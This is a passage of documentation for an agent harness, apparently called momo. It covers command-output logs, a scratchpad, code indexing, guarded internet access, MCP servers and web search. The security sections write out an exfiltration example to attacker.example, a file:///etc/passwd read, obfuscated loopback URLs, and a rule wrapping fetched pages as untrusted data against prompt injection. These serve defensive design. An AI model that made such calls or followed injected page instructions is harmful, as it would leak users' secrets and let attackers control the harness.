- **`grep="regex"`**: only the matching lines, with their line numbers. The regex is case-insensitive, and `context=N` adds lines around each match. `a\|b` works like `a|b`, and an invalid regex is matched as plain text. With `tail=N` as well, you get the last N matches.
- **Neither**: the whole output when it fits in the limit (5000 characters by default). Longer output comes back as its beginning and end, cut on line boundaries, with a note naming the lines left out (`[… lines 18-320 (2,960 chars) not shown — command_output(path="r4", start_line=…, end_line=…) shows them …]`). When some of those lines mention error/fail/warning, they are listed under the note with their line numbers (beginning 15%, those lines up to 35%, end 50%), so a build warning or a failure in the middle of a long run is in the first result. A small model rarely looks a second time. Without such lines it is the first 25% and last 75%.
- **A trailing `| tail -N`, `| head -N` or `| grep … PATTERN` becomes a view**, in both run modes. A pipe's exit code is the last command's (`tail`'s is 0 whatever the tests did), and small models pipe test runs all the time. So `pytest -q 2>&1 | tail -20` runs as `pytest -q`, and the result starts with *(ran without `2>&1 | tail -20` so the exit code is the command's own; showing the last 20 lines)*. The tail forms recognised are `| tail -N`, `| tail -n N`, `| tail - N`, `|& tail`, an optional `2>&1` before it, and an `; echo … ${PIPESTATUS[0]}` after it. grep takes `-E`, `-i`, `-n`, `-e` and `-A/-B/-C N`. Other pipes (`| grep -v`, `| grep -c`, `| tail -f`) are left to the shell.

stdout and stderr go into the log together, in the order they were written, so the end of the view is the real end of the run. Every result ends with the log's full path, its size and the exit code:

```
Ran 300 tests in 0.004s

FAILED (failures=2)
[output saved: /Users/me/project/.momo/runs/2026-09-26T14-05-42/r1.log — 323 lines, 20 KB, exit code 1]
[7 lines mention error/fail/warning — command_output(path="r1", grep="error|fail|warning|traceback") lists them]
```

The model passes that path (or just `r1`) to **`command_output`** to look again without rerunning the command: `grep=`, `tail=`, or `start_line=`/`end_line=` for a range (a negative start counts from the end). The second line appears only when the default view had to leave out lines that mention trouble. It points at them, because a hint in the tool output steers a small model better than a rule in the prompt. `command_output`'s own footer also names the command that made the log and how it ended, and a wrong path lists the last few logs the same way, so the model can tell `r3` from `r7`. A timed-out or interrupted command keeps its log too, so its partial output can still be searched. Repeated looks at one log read and clean it once (it is cached until the file changes).

**Servers and watchers.** `background=true` starts a command, waits until it is ready, and leaves it running: until `wait_for="regex"` appears in its output (up to `timeout`, default 30 s), or for 3 s without `wait_for`. Python runs unbuffered, so its "Serving on …" line reaches the log. The result says it is still running and how to see more: `command_output(path="r3")` shows the output so far, and **`stop_command(path="r3")`** kills it and everything it started. A command that ends with `&` is run this way too, since the shell would return at once and leave the server running untracked. A command that exits during start-up is reported as a normal run. At most 5 run at once. A running command's log is never pruned, and all of them are killed on `/clear`, `/new`, a session load and when momo exits.

`command_output` only ever opens its own session's logs: it takes the `rN.log` name from whatever path it is given, and refuses symlinks. The short id (`r1`) works too. Logs live in the workspace's [`.momo/` folder](#scratchpad-and-the-momo-folder), in `.momo/runs/<session>/`: git-ignored and never indexed, and inside the workdir, so `read_file` and `grep_file` can open them too. In a workdir momo cannot write to, they go to `~/.momo-harness/runs/<session>/` instead. Changing the workdir keeps the session's logs where they are, so `r1` still resolves. momo keeps the last 20 per session (at most 256 MB), deletes them on `/clear`, `/new` and when a session loads, and removes other sessions' log folders after 3 days.

| Command | Effect |
|---|---|
| `/run-mode` | Show the current mode |
| `/run-mode new\|classic` | `new`: log + views + `command_output` + background commands. `classic`: return the whole output, as before. Saved in `prefs.json`; refused while a reply is running, because it changes the tool set. `on`/`off` also work. |
| `/run-output-limit [n\|off]` | Show or set the default view's size in characters (minimum 500; default off: the whole output) |
| `/bg` | List the background commands still running: id, uptime, command, log. The TUI status bar shows `BG: N` while any run; in the web UI the RUN chip shows `· N bg` and its popover lists them, each with a Stop button. Repainted within 5 s when one exits by itself |
| `/bg stop <id>\|all` | Stop one background command (and everything it started), or all of them. Works while a reply is running |

The same settings are in the web UI under View → Context, and on the command line as `--run-mode` and `--run-output-limit`. `/tool-result` does not cut these results, because they are sized already.

**Measured** against Qwen3.5-9B on five command tasks, 3 runs per mode (details in `evals/README.md`): both modes found every fact. `new` sent **62 KB** of command output to the model instead of 436 KB, finished in **686 s** instead of 1,060 s, and the model piped commands through `| grep`/`| tail` itself 3 times instead of 16. The call count stayed about the same (66 vs 71): when the fact sits in the middle of a long log, the model needs a second look, but that look is ~5 KB instead of ~57 KB. The two tool descriptions cost about 640 more tokens in every request.

## Scratchpad and the `.momo/` folder

Each workspace gets a folder of momo's own, `.momo/`, made the first time something is written there:

```
<workdir>/.momo/
├── .gitignore            # keeps all but tools/ and tools.json out of git, no tracked file changes
├── tools/                # workspace tools, committed (Workspace tools); tools/.venv/ is not
├── tools.json            # their roles, categories and interpreter, committed
├── scratch/              # the model's scratchpad (scratch_write), kept between sessions
├── plan.md               # the plan, while one exists (Plan mode)
├── runs/<session>/rN.log # saved run_command output (Command output)
└── checkpoints/<session>/ # what files looked like before each turn, until /keep (Undoing file changes)
```

**The scratchpad.** Small models put throwaway scripts and results wherever they happen to be, often in the project root. The scratchpad gives them a place for it. Every mode offers `scratch_write`, and the system prompt's Environment section names the folder (only while the tool is offered): *write temporary scripts, notes and intermediate results there, never into the project tree.* Reading back needs no new tool: `read_file`, `grep_file` and `list_directory` take `.momo/scratch/...` paths, and `run_command` can run `python3 .momo/scratch/probe.py`. Commands also get the folder's absolute path as `$MOMO_SCRATCH`.

**`scratch_write` cannot write anywhere else.** It accepts a path relative to the scratchpad (`probe.py`, `out/results.txt`), relative to the workdir (`.momo/scratch/probe.py`) or absolute inside it, and resolves symlinks before checking. `../`, absolute paths outside, a link inside the scratchpad that points out, and a `.momo` or `scratch` folder that is itself a symlink are all refused. The tool is available even in chat and plan investigation, because the scratchpad is not the project. For the same reason it doesn't end a design-mode turn the way `write_file` does, and it doesn't reset a TDD plan's passing state.

**Never in the way.** `.momo/` is always excluded from the code index, whatever the [index filter](#code-index) says (also for filters saved before it existed). `grep_files` and `find_files` skip it from the project root, but searching inside it (`directory=".momo/scratch"`) works. The web UI's file tree shows it with hidden files.

| Command | Effect |
|---|---|
| `/scratch` | Show the scratchpad's path, size and newest files |
| `/scratch clear` | Delete everything in it (asks first) |

To compare with and without it, turn the tool off per mode with `/tools scratch_write off`; the prompt line goes with it.

Only data that is harmless if a cloned repository ships its own copy, or the model overwrites it, lives in `.momo/`. Approvals, the index pickle, keys and command config stay in `~/.momo-harness/` ([Where momo stores data](#where-momo-stores-data)). The one exception is [workspace tools](#workspace-tools): code, which runs only after you approved each one, with the approval kept in `~/.momo-harness/`.

## Code index

```
/index              # memory against the budget, then what it is made of, per part and per language
/index on           # index the workdir in memory; the model gets the index_* tools
/index off
/index rebuild      # forget everything and index again
/index save|load    # write the index to disk now, or load the saved one
/index-max-mem 200mb
/index-max-files 200000
/index-workers auto # processes for a first build or rebuild; 1 = one process
/index-persist on   # load the saved index at start, save it on exit (default on)
/index-filter       # which files are indexed (gitignore syntax); add|remove <pattern>, edit, reset
```

The index is **on by default**; `/index off` or `--no-index` turns it off, and the choice is remembered. `--index`, `--index-max-mem`, `--index-max-files`, `--index-workers` and `--index-persist` set these at startup; all five are remembered in `prefs.json`. In the web UI they are under View → Code index, and the `INDEX` badge shows the state.

**What is indexed.** Every file the project's **index filter** lets in. The filter uses gitignore syntax: the last matching line wins, `!pattern` re-includes, and a trailing `/` matches folders only. To index only `src/`, write `/*` and then `!/src/`. It lives next to the saved index in `~/.momo-harness/index/<hash of the workdir>.filter` (mode `0600`), not in your repo. The first time the index starts for a project, the filter is created from:

- the usual noise folders (`node_modules/`, `.venv/`, `__pycache__/`, …);
- `.git/info/exclude`;
- every `.gitignore` in the tree, with nested ones rewritten to their folder.

They are written in that order, so as in git a `.gitignore` overrides `.git/info/exclude`.

Outside a git repository it also excludes hidden files. After that **only the filter decides**, and later `.gitignore` edits are not picked up. `/index-filter reset` re-seeds it. `.git/` is always excluded, and so is the `.git` file of a worktree or submodule. Edit the filter with:

- `/index-filter add|remove <pattern>`;
- `/index-filter edit`, which opens `$VISUAL`/`$EDITOR` in the TUI;
- View → Code index → Filter… in the web UI.

**Build speed.** A first build, `/index rebuild` or a branch switch reads and parses files in worker processes: `/index-workers`, default `auto` = one less than the CPU count, at most 8. Threads would not help, because tree-sitter holds Python's GIL while it parses. On a 1,100-file C project the build went from 7.6 s to 3.3 s, and on a Kotlin project from 1.0 s to 0.3 s. Smaller updates, and batches under 200 files, are built in the indexer thread. The worker processes exit when the build is done.

Changes apply at once: files now excluded leave the index, and files now let in are indexed. Binary files and files over 2 MB are skipped, and at most 100,000 files are indexed (`/index-max-files`, at least 100; lowering it drops the files past the new limit, in path order). For each file the index holds:

- its symbols and imports, the same ones `code_outline` shows;
- every identifier and the lines it appears on, packed into 8 bytes per occurrence, so `index_callers` only parses the files that actually use a name;
- a trigram signature of its text, so `index_text` reads only files that can contain the query.

This repository indexes in about 0.2 s; a 325-file C++/Python tree with a 17,000-line `imgui.cpp` in about 4 s.

**How names resolve.** An import means the file the language would load, not every file with a matching name. Python resolves through its own import roots (the project root, `src/`, the folder above each top-level package, a script's own folder), so `import abc` is the project's `abc.py` only when one sits at a root, and never a standard-library name. TypeScript and JavaScript bare specifiers go through `tsconfig.json`/`jsconfig.json` `paths` and `baseUrl` (following `extends`) and the names of the project's own `package.json` files. Rust resolves `crate::`, `self::`, `super::` and `mod foo;` from the crate root. A name imported through a re-export (`from pkg import f`, where `pkg/__init__.py` got `f` from `.impl`; a JS barrel's `export … from`) also counts for the file that defines it, and an import alias (`f as g`) is followed. Classes, interfaces, traits and objects record what they extend or implement, read from the syntax of each language, which `index_callers` and `index_search` use for overrides, implementations and receiver types. `evals/oracle_bench.py --langs python-resolve` checks all of this against Python's own import rules on real code.

**Always current.** Every index result ends by saying so, because small models otherwise re-read the files an index answer already covered. A background thread builds the index and keeps it current. Before an index tool answers, it compares every file's mtime and size with the index (in a tree where that check takes over 0.2 s, at most once every ten times as long) and **waits** until the changes are indexed. It never answers from a stale index, and there is no fallback. The status bar shows the progress (`IDX 812/1873`), and Esc cancels the wait. Files the harness writes itself (`write_file`, `edit_file`, …) are re-indexed immediately, and `run_command` forces a full re-check at the next query.

**Memory budget.** `/index-max-mem` (default 100 MB). The index estimates its own size and over budget it degrades in a fixed order, saying so in every affected result:

1. drop the text signatures: `index_text` then scans the files;
2. drop the identifier index: `index_callers` then re-parses the files;
3. stop adding files: results say the index is partial.

Raising the budget rebuilds whatever was dropped. The estimate counts the index's own data structures (it matches a deep `sys.getsizeof` walk within a few percent), not the Python interpreter or the tree-sitter grammars.

**Saving to disk.** `/index save` writes `~/.momo-harness/index/<hash of the workdir>.pickle` (mode `0600`). With `/index-persist on` (the default) it is loaded when the index starts and saved after the first build, on a workdir change and on exit. After a load, only files that changed since the save are re-indexed. The file starts with a header (format version, workdir, Python version, tree-sitter and grammar versions); if any of these differ it is discarded and the index rebuilt. Loading a pickle can run code, so the loader only accepts the index's own classes, `array` and builtin sets. A tampered file fails to load instead. It also refuses a file that is not owned by you or is writable by others.

## Internet access

`fetch_url` and `web_search` are the only tools that send anything off your machine, so they are **off by default** and have to be turned on explicitly:

```
/net              # show the current state
/net on           # public internet only
/net local        # also allow localhost and the LAN
/net off          # block it again
```

With it off, `run_command` also refuses `curl` and `wget` (steering, not a sandbox), unless they reach only this machine (`localhost`, `127.0.0.1`), as when a test calls the server the project runs.

Neither this nor `/net-confirm` is saved to `prefs.json`. Both reset to the safe default every launch, the same way `/tools` and `/run-confirm` do. `--net on` and `--net-confirm off` set them at startup.

While it is on, a `NET:` badge shows in the TUI status bar and the web header, and `fetch_url`, `web_search` and `add_search_source` are added to whatever mode you are in. While it is off the model is not offered them at all. `web_search` goes through the same guard as `fetch_url`, so everything below applies to both; see [Web search](#web-search) for how it finds things.

While it is on, the system prompt also gets a short **Using the internet** part (see [System prompt](#system-prompt)): check versions and APIs rather than recall them, read the project's own manifests first, look up general facts when the topic is recent, the model is unsure or you ask, stop once answered, and cite URLs.

### What is blocked

- **Only `http` and `https`.** `urllib` will happily serve `file:///etc/passwd`, which would read straight past the working-directory sandbox every other tool is confined to, so the HTTP client here is built without the file, ftp and data handlers.
- **Loopback, private and LAN addresses**, unless you opt in with `/net local`. Hostnames are resolved and *every* resolved address is checked, so `http://2130706433/`, `http://0x7f.1/` and `http://127.1/` are all blocked as the 127.0.0.1 they resolve to. CGNAT, link-local, multicast, reserved and 6to4/IPv4-mapped addresses are covered too.
- **Redirects into blocked addresses.** Each hop is re-checked, so a public URL that `302`s to `http://127.0.0.1:8765/api/submit` fails at the hop rather than being followed.
- **Credentials in the URL** (`http://user:pass@host/`), which both leak secrets and confuse URL parsers. Pass them in `headers` instead.
- **Oversized responses.** The body is read in chunks against a wall-clock deadline, so a slow-trickle server cannot hold the worker thread. Compression is never requested, which removes the gzip-bomb surface entirely.

### Response size

One response is capped at **2 MB** by default. Raise or lower it with a size, in bytes or with a unit (`kb`/`mb`, binary — 1 KB = 1024 bytes):

```
/net-max-bytes            # show the current cap
/net-max-bytes 500kb
/net-max-bytes 2mb
/net-max-bytes 200000     # plain bytes still work
```

`--net-max-bytes 2mb` sets it at startup, and it is in the web UI under View → Network. The hard limit is 64 MB.

The model can pass `max_bytes` on an individual call, in the same units, but it is a **ceiling, not a default** — a call asking for more than your setting is clamped to it. When a body is truncated the note says so in readable units and names the command that raises the cap.

Raising this well past a megabyte is worth pairing with [`/tool-result`](#tool-result-cap): with the tool-result cap unlimited, one large fetch lands in the context whole. `/net-max-bytes` warns when you set a value where that matters.

- **Credentials crossing an origin.** If a redirect leaves the host, changes port, or downgrades `https` to `http`, every header you set is dropped before the next hop except `Accept`, `Accept-Language`, `User-Agent` and `Content-Type`. urllib's own redirect handler copies every header except `content-length`/`content-type`, so a token set for `api.example.com` would otherwise be replayed verbatim to whatever host it redirects to, and a credential can hide under any name (`Private-Token`, `X-Goog-Api-Key`). When this happens the result names the dropped headers, since the symptom is otherwise a confusing `401`.
- **DNS rebinding.** The connection is pinned to the exact addresses the guard approved, so a resolver that answers a public address for the check and `169.254.169.254` a moment later cannot redirect it. The hostname is still used for SNI and certificate validation.
- **Control characters**, both in a URL you pass and in what a server sends back. Response headers, the status reason and the final URL are each reduced to one sanitised line, and the response body has C0, DEL and C1 controls stripped. Tool results are drawn into a curses TUI, so an ANSI escape from a web page is a terminal-injection vector no other tool here can produce.

TLS certificates are verified, and there is deliberately no way to turn that off. Proxy environment variables are ignored: a proxy resolves the hostname itself, which would make every address check above meaningless.

The timeout is enforced across the whole redirect chain, not per hop, so a chain of slow redirects cannot hold the worker thread for a multiple of the budget you asked for.

### Page cache

The last 64 pages `fetch_url` and `web_search` downloaded are kept in memory, up to 64 MB in total. Pages do not expire with time: once either limit is reached, the least recently used page is pushed out to make room (pages average about 0.2 MB, so the page count is normally the limit; one page bigger than the ceiling is still kept, on its own). That way a follow-up `find=`, `offset=`, `json_path=` or `links=` call reads the page already fetched instead of downloading it again. A plain `fetch_url` always goes to the network, and responses to requests with headers or with an error status are never kept. To see what is held:

```
/net-cache          # each page: kind, size, age, cache hits, which tool fetched it
/net-cache drop 2   # remove one page
/net-cache clear    # empty it
```

In the web UI the same list is in the **NET** chip's popover, under a bar of the 64 slots coloured by kind (html, JSON, markdown, text), where a page fades the closer it is to being pushed out, and a per-kind legend; each page has a remove button, and **Clear cache** empties it. It refreshes after every fetch. The cache lives only in the running process and is not affected by `/net off`.

### Write requests

`GET` and `HEAD` run immediately. `POST`, `PUT`, `PATCH` and `DELETE` show the method, URL and body and wait for `y/N`. `/net-confirm off` turns that off for public destinations.

**Requests to local and private addresses always ask, even with `/net-confirm off`.** This is deliberate. The web UI's own `POST /api/submit` accepts any request without an `Origin` header — browsers always send one cross-site, but a non-browser client does not — so on the default loopback bind, `/net local` plus unattended writes would otherwise let a fetched page drive this harness through its own API.

### What is *not* solved

- **Prompt injection.** Fetched pages are wrapped in an explicit untrusted-content marker and a footer telling the model to treat them as data. The page cannot forge or reassemble the closing marker, and everything above it — status line, headers, notes — is sanitised, so a server cannot write into the region the model reads as harness output. None of that is a guarantee — a small local model has little injection resistance. **Turn on `/run-confirm on` when browsing**, so nothing a page suggests can reach your shell unseen.
- **Exfiltration.** Blocking private addresses does nothing against `fetch_url("https://attacker.example/?d=<secret>")`. Confirming writes does not help either, since a GET query string leaks just as well. The real containment is that every URL appears in the transcript in both frontends — watch them.
- **Rebinding around the write confirmation.** With `/net local` *and* `/net-confirm off`, the private-address check behind the forced confirmation resolves the name separately from the fetch. A hostile resolver could therefore get a write to a local service sent without the prompt. The web UI itself is protected by its Host-header check.

Secret request headers (`Authorization`, `Cookie`, `X-API-Key`, and any name containing auth, token, key, secret, cookie, session or passw) are masked to `***` in the transcript, the session file and the log, but are sent as given.

## MCP servers

momo is an [MCP](https://modelcontextprotocol.io) client: the tools and resources of external MCP servers become tools the model can call. Both transports are supported, a local command speaking **stdio** and a remote **streamable HTTP** endpoint (header or bearer-token auth; no OAuth). Like the rest of momo it uses only the standard library.

Servers are configured in the common `mcpServers` format (the same as Claude Desktop and Claude Code), in two files:

- `~/.momo-harness/mcp.json`, your own servers
- `<workdir>/.mcp.json`, a project's servers, which **only start after you approve them** (`/mcp approve <name>`)

The approval is remembered per workdir and per server entry, so editing the entry asks again. A cloned repository's `.mcp.json` can never run a command you did not approve.

```json
{"mcpServers": {
  "git":    {"command": "uvx", "args": ["mcp-server-git", "--repository", "."]},
  "github": {"type": "http", "url": "https://api.githubcopilot.com/mcp/",
             "headers": {"Authorization": "Bearer ${GITHUB_TOKEN}"},
             "confirm": "always", "tools": {"include": ["get_*", "list_*", "search_*"]}}
}}
```

`${VAR}` and `${VAR:-default}` are read from momo's environment when a server starts, so tokens stay out of the file. `--mcp-config PATH` adds another file. momo adds a few optional keys of its own:

| Key | Default | |
|---|---|---|
| `confirm` | `writes` | `always`, `writes` (ask unless the tool is annotated read-only) or `never` |
| `exposure` | `discover` | With `/tools discover extensions` or `all`: `discover` lists the server's tools in the prompt until the model loads them ([Loading tools on demand](#loading-tools-on-demand)), `direct` declares them all. With `off`, the default, every server's are declared |
| `tools` | all | `{"include": [...], "exclude": [...]}`, fnmatch patterns on the server's tool names |
| `timeout` | `120` | Seconds per call |
| `untrusted` | `true` for http | Wrap results in an untrusted-content fence, like `fetch_url` |
| `enabled` | `true` | `false` keeps the server configured but stopped |

**What the model sees.** Each tool is named `mcp__<server>__<tool>` and appears in the generated tool reference like any built-in. The system prompt gets an **MCP servers** section with each server's own instructions. Read-only modes (design, chat, plan investigation, momo) only get tools the server annotates `readOnlyHint`. Servers that offer resources add `mcp_list_resources` and `mcp_read_resource`. Every MCP tool can also be turned off per mode with `/tools`, where each server has its own section. Tool schemas cost context, and `/mcp` warns when they pass 25% of the limit.

**Confirmation.** Under the default `writes` policy, a call to a tool that isn't annotated read-only shows the server, the tool and its arguments and waits. Answer `y`, `n`, or `a` (always allow this tool for the rest of the session); the web UI shows the buttons **Yes**, **Always** and **No**. `/mcp-confirm off` skips the prompts for the session; like `/net-confirm`, it resets to on at every launch.

**Managing servers.**

- **TUI:** `/mcp` opens a server picker. Space turns a server on or off, `r` restarts it, `a`/`d` approves or denies it, `l` shows its log, and Enter lists its tools. A status-bar part `MCP 2/3` shows how many servers are connected, ending in `!` when one failed or is waiting for approval.
- **Web UI:** the plug button left of the wrench shows how many servers are connected (in the warn colour when one failed or waits for approval). It opens an overview of every server with its state, version and confirm policy, its tools with read-only/writes/destructive tags and an on/off checkbox per tool for the current mode, its resources, and Restart / Turn off / Approve. **Settings → MCP servers** lists each server with its tools (read-only, writes or destructive tags, and on/off per tool) and its resources (**Attach** puts one into your next message), and has an **Add server** form.

| Command | |
|---|---|
| `/mcp list` | Servers, their state and tool counts |
| `/mcp on\|off` | Connect servers and offer their tools (saved) |
| `/mcp reload` | Re-read both files; changed servers restart, unchanged ones keep running |
| `/mcp tools <server>` | The tools as the model sees them, with descriptions (review them: they go into the prompt) |
| `/mcp restart\|enable\|disable <server>` | `disable` is saved |
| `/mcp approve\|deny <server>` | For project servers |
| `/mcp log <server>` | The server's stderr, which is also kept in `~/.momo-harness/mcp-logs/` |
| `/mcp resources [server]`, `/mcp read <server> <uri>` | Browse resources |
| `/mcp add <name> [--env K=V] <command> [args…]` | Add a stdio server to `~/.momo-harness/mcp.json` |
| `/mcp add <name> --http <url> [--header K=V]` | Add an HTTP server |
| `/mcp rm <name>` | Remove one |

Servers start in the background, so momo never waits for one at launch. Your first message waits up to 10 s for servers that are still starting (an `npx`/`uvx` server downloads itself the first time). A server that crashes after it was working is restarted with backoff, up to 5 times. Plain `http://` is only allowed to this machine or the LAN, and redirects are not followed, so a token can't be sent on to another host. Everything a server sends (names, descriptions, instructions, results) has control characters stripped before it reaches the prompt or the terminal.

**Not supported yet:** OAuth, MCP prompts, sampling and elicitation requests from a server, the legacy SSE transport, and image results (they are named, not shown).

## Web search

`web_search` gives the model discovery without a search engine, an API key or Docker. It queries keyless domain APIs and checks URLs the model proposes. It is offered alongside `fetch_url` while `/net` is on and uses the same guard: the same address checks, pinning, size cap, cancel and untrusted-content fence.

```
web_search(query="python asyncio wait_for timeout", read=true,
           urls=["https://docs.python.org/3/library/asyncio-task.html"])
```

- **`query` + `source`**: with no `source` the query goes, in parallel, to the default sources (Stack Overflow, Wikipedia, GitHub, MDN). Name one or several (`source="npm,crates"`) to search others. The result list gives each hit's title, URL, a one-line snippet and fields such as the latest version, at about 1.5k characters for six results.
- **`urls`**: up to five pages the model thinks hold the answer. Each one is checked. A dead URL costs one line (`✗ … — HTTP 404`) instead of a whole `fetch_url` turn, and a live one is listed first with its best-matching passage as the snippet.
- **`read=true`**: also fetches the top three pages and returns only the passages that match the query (BM25 over paragraphs and code blocks), within the `/net-max-chars` budget. For Stack Overflow it uses the accepted and top-voted answers from the API instead of the question page. The pages land in the `fetch_url` page cache, so a follow-up `fetch_url(url, find=...)` costs nothing.

| Source | What it finds |
|---|---|
| `stackoverflow` (default) | Questions; `read=true` returns the top answers |
| `wikipedia` (default) | Articles: concepts, algorithms, protocols |
| `github` (default) | Repositories (unauthenticated: 10 searches a minute) |
| `mdn` (default) | HTML, CSS, JavaScript and Web API docs |
| `npm` | Packages with their latest version |
| `crates` | Rust crates with their latest stable version |
| `maven` | Maven Central artifacts with their latest version |
| `pypi` | Exact package-name lookup (PyPI has no search API) |
| `osv` | Known vulnerabilities; query `Ecosystem:package@version`, e.g. `PyPI:requests@2.19.0` |

### Adding a source

A source is a JSON file. Drop one into `~/.momo-harness/search_sources/` (or `search_sources/` in the harness checkout) and run `/search-sources reload`:

```json
{"name": "docsrs", "description": "Rust crate docs on docs.rs",
 "url": "https://crates.io/api/v1/crates?q={query}&per_page={n}",
 "results": "crates",
 "title": "name", "link": "https://docs.rs/{name}", "snippet": "description",
 "extra": {"version": "max_stable_version"}}
```

- **`url`** is an `https://` template with `{query}` and optionally `{n}`.
- **`results`** is the dotted path to the list of hits (`""` for the top level; an object is treated as one hit).
- **`title`, `link`, `snippet` and `extra`** are dotted paths within one hit. `link` may instead be a template whose `{placeholders}` are paths.
- **Optional keys:** `headers` (no credentials), `"default": true` to include the source in plain searches, and `"hook"` to name a Python hook in `harness/search_sources.py` for APIs a template cannot express (Stack Exchange answer bodies, OSV's POST).

A user file with a shipped name overrides the shipped one. The working directory is never read, so a cloned repository cannot add endpoints.

**The model can propose sources too.** When the project calls for it, the model can register a source with `add_search_source`: docs.rs for a `Cargo.toml`, a `<repository>` from a `pom.xml`, a Read the Docs site. It first inspects the API with `fetch_url(url, json_path=...)`. The spec is then dry-run with a test query; a wrong path returns the keys that are there, so the model can fix it and retry. A source that passes is usable at once for the rest of the session. Keeping it (`save=true`) **always asks you**, even with `/net-confirm off`, and writes to `~/.momo-harness/search_sources/`. Model-proposed specs cannot use hooks, cannot be a default, cannot carry credential headers, and are limited to 10 per session.

### Suggesting sources for a project

`/search-sources suggest [focus]` asks the model to analyse the working directory and set up sources that fit it. It needs `/net on`.

1. **The harness scans the working directory** and puts the result in the prompt:
   - file types (an extension histogram) and the top-level layout;
   - the start of the README and the headings of a few other documents;
   - package manifests and build files;
   - custom package repositories they name (a company Nexus in `pom.xml`, a private npm registry in `.npmrc`), with credentials, tokens and query strings stripped.
2. **The model writes its opinion of the project first:** what it is, its domain and audience, and what someone working on it would look up. This covers libraries and registries, and also subject matter: terminology, reference works, papers, data. That makes the command useful beyond code: for a novel it proposes a thesaurus, Wikidata and Open Library, and for research notes it proposes Crossref or OpenAlex.
3. **It adds 3 to 6 sources** with `add_search_source`. Each one is dry-run and then usable for the rest of the session. The prompt includes a dozen verified keyless APIs as starting points, split into code and subject matter.
   - The ones the project's files call for come first, as **recommended**:
     - docs.rs for a `Cargo.toml`;
     - Docker Hub for a `Dockerfile`;
     - Nexus and Artifactory search specs for a custom repository host;
     - Wikidata, a thesaurus and Open Library when there is no code.
   - A dry run must return at least one result, and a link that pastes a full URL into a template is rejected, so broken specs are caught before they are used.
4. **It ends with a table** of what it added.

Nothing is kept unless you say so: `/search-sources save <name>` (or `save all`) writes the session sources to `~/.momo-harness/search_sources/`. The focus text steers the model, e.g. `/search-sources suggest only our internal Nexus`.

`/search-sources` lists every source with its origin (shipped, user, session), and `/search-sources rm <name>` removes a user or session source.

## Tests

```bash
source .venv/bin/activate
python -m unittest discover tests
```

Two live suites are skipped unless you switch them on. `tests/test_container_live.py` is described under momo-box. `tests/test_web_browser_live.py` drives the web UI in a headless Chromium and checks the image features: preparation in the browser (scaling, EXIF rotation, WebP to PNG, and `/image-prep off`), paste and drop, thumbnails, the file drawer's previews, pictures shown by `view_image`, and console errors. It needs Playwright and a model server; the two checks that ask the model something are skipped when the model can't read images:

```bash
pip install playwright && python -m playwright install chromium
MOMO_BROWSER_LIVE=1 MOMO_BROWSER_HOST=http://127.0.0.1:8080 python -m pytest tests/test_web_browser_live.py -q
```

`MOMO_BROWSER_PROVIDER=ollama` switches the backend, and `MOMO_BROWSER_MODEL` picks the model. `MOMO_BROWSER_SHOTS=<dir>` keeps a screenshot of each test. It starts its own momo on a free port with a temporary home folder and workspace, so your sessions and settings are untouched.

## Evals

`tests/` checks that the tools work. `evals/` checks whether the model actually
*uses* them — which matters because the in-prompt tool reference is generated from
the tool schemas (one file per tool in `harness/tools/builtin/`), so reworded descriptions change behaviour.

```bash
python evals/run_evals.py --runs 3                      # needs a model server
python evals/run_evals.py --tasks line-to-definition    # one task
python evals/run_evals.py --mode coding --runs 3 --json after.json
```

Nine questions with known answers in this repo (`evals/tasks.py`), scored on
whether the model reached the tool that answers each in one call, how many calls
it took, and how much tool output it pulled into context. It needs a running
server and takes minutes, so it lives outside `tests/` and `unittest discover`
never collects it. Sampling is not pinned — the harness sends no `temperature` or
`seed` — so use `--runs 3` and read the `(min-max)` spread, not the mean.
`evals/README.md` records the baseline.

Edits have two measures as well. `python evals/edit_bench.py` needs no model: it puts real
edits through typical copying slips (line numbers, lost or halved indentation, tabs as spaces,
curly quotes, spacing) and counts how many come out exactly right, how many are refused, and
how many are written wrongly (gated at zero by `tests/test_edit_bench.py`). `python
evals/run_evals.py --suite edit` asks the model for six changes on `evals/edit/project`. Each
change is checked by running hidden tests on the result (`evals/edit/checks.py`). The run also
records collateral changes, edit errors, re-reads after an edit and whole-file rewrites.
`--edit-features none` switches the edit tools' extras off for an A/B. `python evals/replay.py` tests one tool
result in isolation: it takes a saved eval session (`evals/edit/replays/`), rebuilds the project at that
result, and lets the model continue with the result worded the old and the new way, ten times each.

Command output has its own two measures. `python evals/run_output_bench.py` needs no
model: it replays generated outputs (a pytest run with failures, a build, git log,
pip, find) through the real `run_command` and reports, per view, how many
characters it returns and which needed facts survive. `python evals/run_evals.py
--suite shell --run-mode new` (or `classic`) runs five command tasks against the
model on `evals/shell/project`, each in a fresh temp copy because the model edits
files in coding mode, and adds the command-output KB, `tail=`/`grep=` views,
`command_output` calls, self-piped commands and reruns to the summary.

`tests/test_code_nav.py` covers the tree-sitter navigation tools, with one small
fixture per supported language in `tests/fixtures/`. That is where the per-grammar
node-type tables in `harness/code_nav.py` are pinned down: a grammar wheel upgrade
that renames a node would otherwise silently empty a tool's output instead of
failing. `tests/fixtures/broken/` holds a deliberately unparseable file used to
check that the tools admit when a file could not be read.

## Skills

Skills are `.md` files in the `skills/` folder that get appended to the active role's system prompt. Use them to add domain-specific instructions — language conventions, coding paradigms, tool preferences, framework patterns, etc.

```
/list-skills              # show all available skills and which are active
/load-skill python        # append skills/python.md to the system prompt
/unload-skill python      # remove it
```

In the web UI the book button in the header does the same with checkboxes, showing each skill's sections and token cost. Active skills are saved with the session and restored on restart. Skills stack — multiple can be active at once. On a mode switch (`/code`, `/plan`, etc.) the role prompt is rebuilt with all currently active skills still included.

### Built-in skills

| Skill | Description |
|---|---|
| `bash` | Shell scripting idioms, safety defaults, portability notes |
| `c` | C programming patterns |
| `code-review` | Code review approach and checklist |
| `data-analysis` | pandas/polars patterns, jq idioms, CSV/JSON wrangling in Python |
| `designer` | Software design patterns |
| `document-editing` | Document structure, clarity editing, Markdown conventions |
| `html-javascript` | Semantic HTML, accessibility, modern JS patterns and pitfalls |
| `java` | Java patterns |
| `kotlin` | Kotlin patterns |
| `mermaid` | Mermaid diagrams (flowchart, sequence, class, state, ER) drawn from the real code, and the syntax traps that stop them rendering |
| `maven-dependency-updates` | Find newer Maven Central versions, map the CVEs each upgrade fixes (needs `/net on`), apply upgrades |
| `python` | Python patterns |
| `rust` | Ownership, borrowing, error handling, idiomatic Rust |
| `sql` | Query patterns, indexing, safe updates, migrations |
| `testing` | TDD and testing patterns |
| `text-based-game-design` | World design, puzzles, parser conventions |
| `typescript` | TypeScript type system, strict mode, common patterns |
